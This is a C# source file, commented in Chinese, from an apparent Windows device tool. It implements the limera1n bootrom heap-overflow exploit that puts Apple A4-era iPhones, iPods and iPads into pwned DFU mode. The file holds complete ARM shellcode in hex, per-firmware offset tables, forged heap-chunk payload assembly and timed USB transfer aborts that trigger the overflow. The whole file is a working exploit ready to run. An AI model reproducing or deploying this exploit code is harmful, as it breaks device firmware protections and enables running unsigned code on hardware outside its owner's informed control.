using System;
using System.Collections.Generic;
using System.Globalization;
using System.Runtime.InteropServices;
using System.Threading;

namespace iMag.Services;

/// <summary>
/// A4（S5L8920 / S5L8922 / S5L8930）的 limera1n：把设备送进 pwned DFU。
///
/// 算法来自 geohot 的 limera1n 堆溢出，流程与 ipwndfu / primepwn 一致：
///   1. 通过 DFU 上传 16 个伪造的堆块 + shellcode；
///   2. 读一次状态，再发一次 0x800 字节的下载请求，**10 毫秒就超时**；
///      主机侧中止这次传输，正是漏洞触发的时机（macOS 上这一步叫 abort pipe 0）；
///   3. 设备复位后重新枚举，InstanceId 里出现 PWND:[limera1n] 即成功。
///
/// 走 WinUSB（见 <see cref="WinUsbDfu"/>），设备需要绑定 WinUSB / libusbK。
/// 苹果自带的 usbaapl64 是内核驱动，不允许用户态直接收发控制传输。
/// </summary>
public static class Limera1n
{
    /// <summary>串口里的漏洞标记。</summary>
    private const string PwnMarker = "PWND:[limera1n]";

    /// <summary>
    /// 手动指定中止点（毫秒）。设了就优先用它，否则按机器实测值走。
    /// </summary>
    private static double AbortOverride
    {
        get
        {
            var env = Environment.GetEnvironmentVariable("IMAG_LIMERA1N_ABORT_MS");
            return double.TryParse(env, NumberStyles.Float, CultureInfo.InvariantCulture, out double v)
                   && v > 0 && v < 5000 ? v : 0;
        }
    }

    /// <summary>整个流程串行执行，避免两次点击同时抢 USB。</summary>
    private static readonly object Gate = new();

    public sealed class Result
    {
        public bool Ok { get; init; }
        public bool AlreadyPwned { get; init; }
        /// <summary>中文说明，界面可直接显示。</summary>
        public string Message { get; init; } = "";
        /// <summary>原始细节，只进日志。</summary>
        public string Detail { get; init; } = "";
    }

    /// <summary>这个芯片能不能用 limera1n。</summary>
    public static bool Supports(uint cpid) => cpid is 0x8920 or 0x8922 or 0x8930;

    // ------------------------------------------------------------------ 主流程

    /// <summary>执行漏洞利用。会阻塞，需在后台线程调用。</summary>
    public static Result Run(IProgress<string>? log, CancellationToken ct)
    {
        lock (Gate)
        {
            // 10 毫秒的传输超时靠系统定时器，默认精度 15.6 ms 不够
            timeBeginPeriod(1);
            try
            {
                return RunCore(log, ct);
            }
            catch (Exception ex)
            {
                DiagTracer.Trace("Pwn", "limera1n 异常：" + ex);
                return new Result { Message = "漏洞利用过程出错", Detail = ex.ToString() };
            }
            finally
            {
                timeEndPeriod(1);
            }
        }
    }

    private static Result RunCore(IProgress<string>? log, CancellationToken ct)
    {
        var dev = FindDfu(out var error);
        if (dev == null)
            return new Result { Message = error, Detail = error };

        Step(log, "找到设备：" + Short(dev.InstanceId));
        if (dev.InstanceId.Contains("PWND:[", StringComparison.OrdinalIgnoreCase))
            return new Result { Ok = true, AlreadyPwned = true, Detail = dev.InstanceId };

        uint cpid = ParseHex(Field(dev.InstanceId, "CPID:"));
        string srtg = Field(dev.InstanceId, "SRTG:[");
        if (!Supports(cpid))
            return new Result { Message = "这个芯片不支持 limera1n", Detail = dev.InstanceId };

        var constants = ConstantsFor(cpid, srtg, out uint exploitLr);
        if (constants == null)
            return new Result { Message = "找不到对应固件的偏移表", Detail = dev.InstanceId };

        DiagTracer.Trace("Pwn", $"limera1n: cpid={cpid:X} srtg={srtg} lr={exploitLr:X}");

        var payload = BuildPayload(constants, exploitLr);

        // 0x800 的数据阶段在不同机器、不同端口上从几毫秒到几十毫秒不等。
        // 先量一遍，把中止点定在它结束之前一点：掐太早只送出去一两个包，不够触发。
        double window = MeasureWindow(dev, payload, ct, out double inFlight);
        Step(log, $"中止点 {window:F1} ms");

        // 中止点必须落在「已经发出去一部分、但整块还没传完」的窗口里。
        // 传输时长会随机器和端口浮动，量出来的值偶尔正好压在边界上，
        // 所以整块传完就往前退一档再试，别把一次机会赌在一个数上。
        var plan = new List<double>();
        void AddPoint(double v)
        {
            v = Math.Clamp(v, 1.0, 400.0);
            foreach (double p in plan)
                if (Math.Abs(p - v) < 0.5) return;
            plan.Add(v);
        }

        if (AbortOverride > 0)
        {
            AddPoint(AbortOverride);
        }
        else
        {
            // 宁可先掐早一点：整块传完的那一档设备会直接落回普通 DFU / iOS，
            // 这一轮就没有重试机会了，只能再按一次 HOME+电源。
            if (inFlight > 0) AddPoint(inFlight * 0.7);
            AddPoint(12.0);
            if (inFlight > 0) AddPoint(inFlight);
            plan.Sort();
            if (plan.Count > 3) plan.RemoveRange(3, plan.Count - 3);
        }

        for (int attempt = 0; attempt < plan.Count; attempt++)
        {
            ct.ThrowIfCancellationRequested();
            double abortMs = plan[attempt];
            if (attempt > 0) Step(log, $"换中止点 {abortMs:F1} ms 再试");

            if (!Attempt(dev, payload, abortMs, log, ct, out var why))
                DiagTracer.Trace("Pwn", $"第 {attempt + 1} 次尝试失败：{why}");

            if (WaitForPwned(TimeSpan.FromSeconds(20), out dev, ct))
            {
                Step(log, "完成");
                return new Result { Ok = true, Detail = dev!.InstanceId };
            }

            // 失败了设备可能已经回到普通 DFU，再来一次；回不来就先等驱动守望把它接上
            var again = WaitOpenable(TimeSpan.FromSeconds(30), ct);
            if (again == null)
            {
                DiagTracer.Trace("Pwn", "复位后设备没有回到可用的 DFU");
                break;
            }
            if (again.InstanceId.Contains("PWND:[", StringComparison.OrdinalIgnoreCase))
            {
                Step(log, "完成");
                return new Result { Ok = true, Detail = again.InstanceId };
            }

            dev = again;
            Step(log, "设备已回到普通 DFU，再试一次");
        }

        return new Result { Message = "漏洞利用没有成功，重新进 DFU 再试" };
    }

    /// <summary>
    /// 完整试一次，顺序与 ipwndfu 的 limera1n.py 一致：
    ///   载荷 → getstatus(1) → 0x800 中途掐断 → 零长度上传
    ///   → 端口复位 → 零长度 DNLOAD + 3 次 GETSTATUS → 再端口复位
    /// 那两次端口复位不能省：第一次是因为 EP0 被撤掉之后彻底没法用了，
    /// 第二次是让设备重新枚举，串口里才会带上 PWND 标记。
    /// </summary>
    private static bool Attempt(WinUsbDfu.Device dev, byte[] payload, double abortMs,
        IProgress<string>? log, CancellationToken ct, out string why)
    {
        why = "";

        using (var session = WinUsbDfu.Session.Open(dev, out var openError))
        {
            if (session == null) { why = "打不开设备：" + openError; return false; }

            session.SetTimeout(1500);
            session.Control(0x21, 4, 0, 0, null, 0, out _);      // CLRSTATUS：状态机归零

            Step(log, "发送利用载荷");
            session.SetTimeout(5000);
            if (!SendPayload(session, payload, ct, out var sendError))
            {
                why = "传输载荷失败：" + sendError;
                return false;
            }

            session.Control(0xA1, 1, 0, 0, new byte[1], 1, out _);

            Step(log, "触发漏洞");
            var big = new byte[0x800];
            Array.Fill(big, (byte)'A');
            bool cancelled = session.AbortAfter(0x21, 1, big, 0x800, abortMs, out var detail, out bool done);
            DiagTracer.Trace("Pwn", "overflow " + detail);
            if (done) DiagTracer.Trace("Pwn", "这一档已经整块传完，说明中止点偏晚");
            if (!cancelled && !done) DiagTracer.Trace("Pwn", "这次没能撤掉传输");

            session.SetTimeout(1500);
            // 请求号 2 是 DFU_UPLOAD，不是 ABORT（ABORT 是 6）。参考实现就是在这里发一个
            // 零长度的上传请求，并预期它抛错——EP0 已经被掐断，成功反而是异常。
            session.Control(0x21, 2, 0, 0, null, 0, out _);
        }

        Step(log, "复位 USB 端口");
        if (!DfuDriver.PortReset(dev.InstanceId)) { why = "端口复位失败"; return false; }

        var back = WaitOpenable(TimeSpan.FromSeconds(40), ct);
        if (back == null) { why = "复位后设备没有回来"; return false; }

        using (var session = WinUsbDfu.Session.Open(back, out var reopen))
        {
            if (session == null) { why = "复位后打不开设备：" + reopen; return false; }

            Step(log, "校验镜像");
            session.SetTimeout(1500);
            session.Control(0x21, 1, 0, 0, null, 0, out _);      // 零长度 DNLOAD：请求镜像校验

            var six = new byte[6];
            for (int i = 0; i < 3; i++)
            {
                ct.ThrowIfCancellationRequested();
                session.Control(0xA1, 3, 0, 0, six, 6, out _);
                Thread.Sleep(60);
            }
        }

        Step(log, "让设备重新枚举");
        DfuDriver.PortReset(back.InstanceId);
        return true;
    }

    /// <summary>
    /// 量 0x800 的数据阶段有多长：从小到大试，第一档「已经自己传完」的时间就是上界，
    /// 取它的四分之三当止点；同时回传上一档（确认还在传输中）留给失败重试用。
    /// 全没量出来时回落到 12 ms（iPod touch 4 / 8930 实测）。
    /// </summary>
    private static double MeasureWindow(WinUsbDfu.Device dev, byte[] payload, CancellationToken ct, out double inFlight)
    {
        var ladder = new[] { 3.0, 5.0, 8.0, 12.0, 16.0, 24.0, 32.0, 48.0 };
        inFlight = 0;

        WinUsbDfu.Session? session;
        try { session = WinUsbDfu.Session.Open(dev, out _); }
        catch { session = null; }
        if (session == null) return 12.0;

        using (session)
        {
            session.SetTimeout(5000);
            if (!SendPayload(session, payload, ct, out _)) return 12.0;

            foreach (double t in ladder)
            {
                ct.ThrowIfCancellationRequested();
                session.Control(0x21, 4, 0, 0, null, 0, out _);

                var big = new byte[0x800];
                Array.Fill(big, (byte)'A');
                session.AbortAfter(0x21, 1, big, 0x800, t, out _, out bool completed);

                if (completed)
                {
                    // 上一档是最后一个确认还没传完的时间点，它比任何比例都靠得住
                    double use = inFlight > 0 ? Math.Min(inFlight, t * 0.75) : Math.Max(1.0, t * 0.75);
                    DiagTracer.Trace("Pwn", $"{t} ms 时已经传完，中止点取 {use:F1} ms（上一档 {inFlight:F1}）");
                    return use;
                }

                inFlight = t;
            }
        }

        DiagTracer.Trace("Pwn", "没量出传输时长，中止点用 12 ms");
        return 12.0;
    }

    /// <summary>等到能真正打开的设备（驱动会被苹果抢走，守望要时间）。</summary>
    private static WinUsbDfu.Device? WaitOpenable(TimeSpan timeout, CancellationToken ct)
    {
        var until = DateTime.UtcNow + timeout;
        while (DateTime.UtcNow < until)
        {
            ct.ThrowIfCancellationRequested();
            var d = FindDfu(out _);
            if (d != null) return d;
            Thread.Sleep(400);
        }
        return null;
    }

    // ------------------------------------------------------------------ 载荷

    private static bool SendPayload(WinUsbDfu.Session session, byte[] payload, CancellationToken ct, out string err)
    {
        err = "";
        int index = 0;
        while (index < payload.Length)
        {
            ct.ThrowIfCancellationRequested();
            int amount = Math.Min(0x800, payload.Length - index);
            var chunk = new byte[amount];
            Array.Copy(payload, index, chunk, 0, amount);
            int rc = session.Control(0x21, 1, 0, 0, chunk, (ushort)amount, out int win32);
            if (rc != amount)
            {
                err = $"offset {index} 期望 {amount} 实得 {rc} win32={win32}";
                return false;
            }
            index += amount;
        }
        return true;
    }

    /// <summary>
    /// 16 个 64 字节的伪造堆块 + shellcode 去掉占位段 + 常量。
    /// shellcode 末尾 22 个字是 0xBAD00001 起的占位符，由常量表按机型替换。
    /// 布局与 ipwndfu 的 limera1n.py 完全一致。
    /// </summary>
    private static byte[] BuildPayload(uint[] constants, uint exploitLr)
    {
        var shell = Convert.FromHexString(ShellcodeHex);
        int tail = constants.Length * 4;
        int placeholders = shell.Length - tail;
        if (placeholders <= 0) throw new InvalidOperationException("shellcode 长度与常量表不匹配");

        var payload = new byte[(64 * 16) + placeholders + tail];
        for (int i = 0; i < 16; i++)
        {
            int o = i * 64;
            WriteU32(payload, o + 0, 0x405);
            WriteU32(payload, o + 4, 0x101);
            WriteU32(payload, o + 8, 0x84000400 + 1);
            WriteU32(payload, o + 12, exploitLr);
            for (int k = 0; k < 48; k++) payload[o + 16 + k] = 0xCC;
        }
        Array.Copy(shell, 0, payload, 64 * 16, placeholders);
        for (int i = 0; i < constants.Length; i++)
            WriteU32(payload, (64 * 16) + placeholders + (i * 4), constants[i]);

        return payload;
    }

    /// <summary>诊断用：按芯片与 iBoot 版本生成一份载荷。</summary>
    public static byte[] PayloadFor(uint cpid, string srtg, out uint exploitLr)
    {
        var constants = ConstantsFor(cpid, srtg, out exploitLr);
        if (constants == null) throw new ArgumentOutOfRangeException(nameof(cpid));
        return BuildPayload(constants, exploitLr);
    }

    private static uint[]? ConstantsFor(uint cpid, string srtg, out uint exploitLr)
    {
        switch (cpid)
        {
            case 0x8920:                            // iPhone 3GS
                exploitLr = 0x84033FA4;
                return srtg.Equals("iBoot-359.3", StringComparison.OrdinalIgnoreCase)
                    ? Constants359_3 : Constants359_3_2;
            case 0x8922:                            // iPod touch 3
                exploitLr = 0x84033F98;
                return Constants359_5;
            case 0x8930:                            // iPhone 4 / iPod touch 4 / iPad
                exploitLr = 0x8403BF9C;
                return Constants574_4;
            default:
                exploitLr = 0;
                return null;
        }
    }

    private static void WriteU32(byte[] buf, int offset, uint value)
    {
        buf[offset + 0] = (byte)value;
        buf[offset + 1] = (byte)(value >> 8);
        buf[offset + 2] = (byte)(value >> 16);
        buf[offset + 3] = (byte)(value >> 24);
    }

    // ------------------------------------------------------------------ 设备

    /// <summary>找 DFU 设备。找不到时 <paramref name="error"/> 是给用户看的一句话。</summary>
    private static WinUsbDfu.Device? FindDfu(out string error)
    {
        error = "";
        List<WinUsbDfu.Device> all;
        try
        {
            all = WinUsbDfu.Enumerate();
        }
        catch (Exception ex)
        {
            error = "枚举 USB 设备失败";
            DiagTracer.Trace("Pwn", "枚举异常：" + ex);
            return null;
        }

        if (all.Count == 0)
        {
            error = "没有找到 DFU 模式下的设备";
            return null;
        }

        // 苹果驱动（usbaapl64）下设备也在列表里，但 WinUsb_Initialize 会失败
        foreach (var dev in all)
        {
            using var probe = WinUsbDfu.Session.Open(dev, out var why);
            if (probe != null)
                return dev;
            DiagTracer.Trace("Pwn", "打不开 " + Short(dev.InstanceId) + "：" + why);
        }

        error = "系统没有把 DFU 设备交给程序，需要先换一次 USB 驱动（见页面上的「USB 驱动」）";
        return null;
    }

    private static bool WaitForDfu(TimeSpan timeout, out WinUsbDfu.Device? dev, CancellationToken ct)
    {
        var until = DateTime.UtcNow + timeout;
        while (DateTime.UtcNow < until)
        {
            ct.ThrowIfCancellationRequested();
            var d = FindDfu(out _);
            if (d != null) { dev = d; return true; }
            Thread.Sleep(250);
        }
        dev = null;
        return false;
    }

    /// <summary>
    /// 轮询等串口里出现 PWND 标记。只看设备节点，不要求能打开 ——
    /// 设备刚复位时驱动可能还没绑好，但 InstanceId 已经能读到。
    /// </summary>
    private static bool WaitForPwned(TimeSpan timeout, out WinUsbDfu.Device? dev, CancellationToken ct)
    {
        var until = DateTime.UtcNow + timeout;
        while (DateTime.UtcNow < until)
        {
            ct.ThrowIfCancellationRequested();
            try
            {
                foreach (var d in WinUsbDfu.Enumerate())
                {
                    if (!d.InstanceId.Contains(PwnMarker, StringComparison.OrdinalIgnoreCase)) continue;
                    dev = d;
                    return true;
                }
            }
            catch (Exception ex)
            {
                DiagTracer.Trace("Pwn", "枚举异常：" + ex.Message);
            }
            Thread.Sleep(200);
        }
        dev = null;
        return false;
    }

    private static string Short(string instanceId)
    {
        // USB\VID_05AC&PID_1227\CPID:8930_..._SRTG:[IBOOT-574.4] → CPID:8930…SRTG:[IBOOT-574.4]
        int at = instanceId.LastIndexOf('\\');
        return at < 0 ? instanceId : instanceId[(at + 1)..];
    }

    /// <summary>从 InstanceId 里取 "CPID:8930" / "SRTG:[iBoot-574.4]" 这类字段。</summary>
    private static string Field(string instanceId, string key)
    {
        int at = instanceId.IndexOf(key, StringComparison.OrdinalIgnoreCase);
        if (at < 0) return "";
        int start = at + key.Length;
        int end = start;
        while (end < instanceId.Length && instanceId[end] != ']' && instanceId[end] != '_') end++;
        return instanceId[start..end];
    }

    private static uint ParseHex(string text)
        => uint.TryParse(text, System.Globalization.NumberStyles.HexNumber, null, out var v) ? v : 0;

    /// <summary>诊断：列出 WinUSB 看到的 Apple DFU 接口，用来判断驱动是否就位。</summary>
    public static string Probe()
    {
        lock (Gate)
        {
            var sb = new System.Text.StringBuilder();
            sb.AppendLine(WinUsbDfu.Diagnose());
            var all = WinUsbDfu.Enumerate();
            sb.AppendLine($"DFU 接口 {all.Count} 个");
            foreach (var dev in all)
            {
                using var s = WinUsbDfu.Session.Open(dev, out var why);
                sb.AppendLine(s == null ? $"{dev.Pid:X4} 打不开 {why}" : $"{dev.Pid:X4} {Short(dev.InstanceId)}");
            }
            return sb.ToString();
        }
    }

    private static void Step(IProgress<string>? log, string text)
    {
        log?.Report(text);
        DiagTracer.Trace("Pwn", text);
    }

    [DllImport("winmm.dll", EntryPoint = "timeBeginPeriod")]
    private static extern uint timeBeginPeriod(uint ms);

    [DllImport("winmm.dll", EntryPoint = "timeEndPeriod")]
    private static extern uint timeEndPeriod(uint ms);

    // ------------------------------------------------------------------ 常量表

    // 8920 / iBoot-359.3
    private static readonly uint[] Constants359_3 =
    {
        0x84031800, 0x00000400, 0x000083D4, 0x84034000, 0x000043C9, 0x00005DED,
        0x84024820, 0x00008E7D, 0x0000349D, 0x84000000, 0x00024000, 0x84024228,
        0x00001CCD, 0x65786563, 0x00001F79, 0x00003969, 0x00001FA1, 0x00000060,
        0x00000050, 0x00001FE5, 0x00002655, 0x0000277B,
    };

    // 8920 / 其它 iBoot（359.3.2）
    private static readonly uint[] Constants359_3_2 =
    {
        0x84031800, 0x00000400, 0x000083DC, 0x84034000, 0x000043D1, 0x00005DF5,
        0x84024820, 0x00008E85, 0x000034A5, 0x84000000, 0x00024000, 0x84024228,
        0x00001CCD, 0x65786563, 0x00001F81, 0x00003971, 0x00001FA9, 0x00000060,
        0x00000050, 0x00001FED, 0x0000265D, 0x00002783,
    };

    // 8922 / iBoot-359.5
    private static readonly uint[] Constants359_5 =
    {
        0x84031800, 0x00000400, 0x00008564, 0x84034000, 0x000043B9, 0x00005F75,
        0x84024750, 0x0000901D, 0x000036E5, 0x84000000, 0x00024000, 0x84024158,
        0x00001A51, 0x65786563, 0x00001F25, 0x000039DD, 0x00001F0D, 0x00000064,
        0x00000060, 0x00002113, 0x00002665, 0x0000276D,
    };

    // 8930 / iBoot-574.4
    private static readonly uint[] Constants574_4 =
    {
        0x84039800, 0x00000400, 0x000084DC, 0x8403C000, 0x00004E8D, 0x0000690D,
        0x8402E0E0, 0x000090C9, 0x00004C85, 0x84000000, 0x0002C000, 0x8402DBCC,
        0x00003B95, 0x65786563, 0x00007469, 0x00005A5D, 0x00007451, 0x00000068,
        0x00000064, 0x0000412D, 0x000046DB, 0x000047DB,
    };

    /// <summary>
    /// limera1n 的 shellcode（368 字节，末尾 22 个字是 0xBAD00001 起的占位符）。
    /// 与 ipwndfu 的 bin/limera1n-shellcode.bin、primepwn 的 limera1n.h 完全一致。
    /// </summary>
    private const string ShellcodeHex =
        "08e0c046c046c046c046c046c046c046c046c046794604393f48884205d03f4a3f4b98473c4b013318473e4885460120" +
        "012100223c4b984700203c4b98473c4830a178223b4b98473b4b3c483c499847041c3c49086800220a603b4b9847002c" +
        "f2db364d2868394988420fd1a868e9682a696b69ac690094ec6901942c6a02946c68a047686000212960dde72b48211c" +
        "00222f4b98470028d6d0284b00930194041c694601aa00f009f818b923490022284b9847201c284b9847c5e7f0b55e46" +
        "5546444670b406af244c6d462d1bad460023234c2c1923600492059106930e688a469b461649884642688a4207dc9046" +
        "201c311c1b4ca047041c1b4b0cb101241a4b18472050574e443a5b6c696d657261316e5d000000000100d0ba0200d0ba" +
        "0300d0ba0400d0ba0500d0ba0600d0ba0700d0ba0800d0ba0900d0ba0a00d0ba0b00d0ba0c00d0ba0d00d0ba0e00d0ba" +
        "0f00d0ba1000d0ba1100d0ba1200d0ba1300d0ba1400d0ba1500d0ba1600d0ba";
}
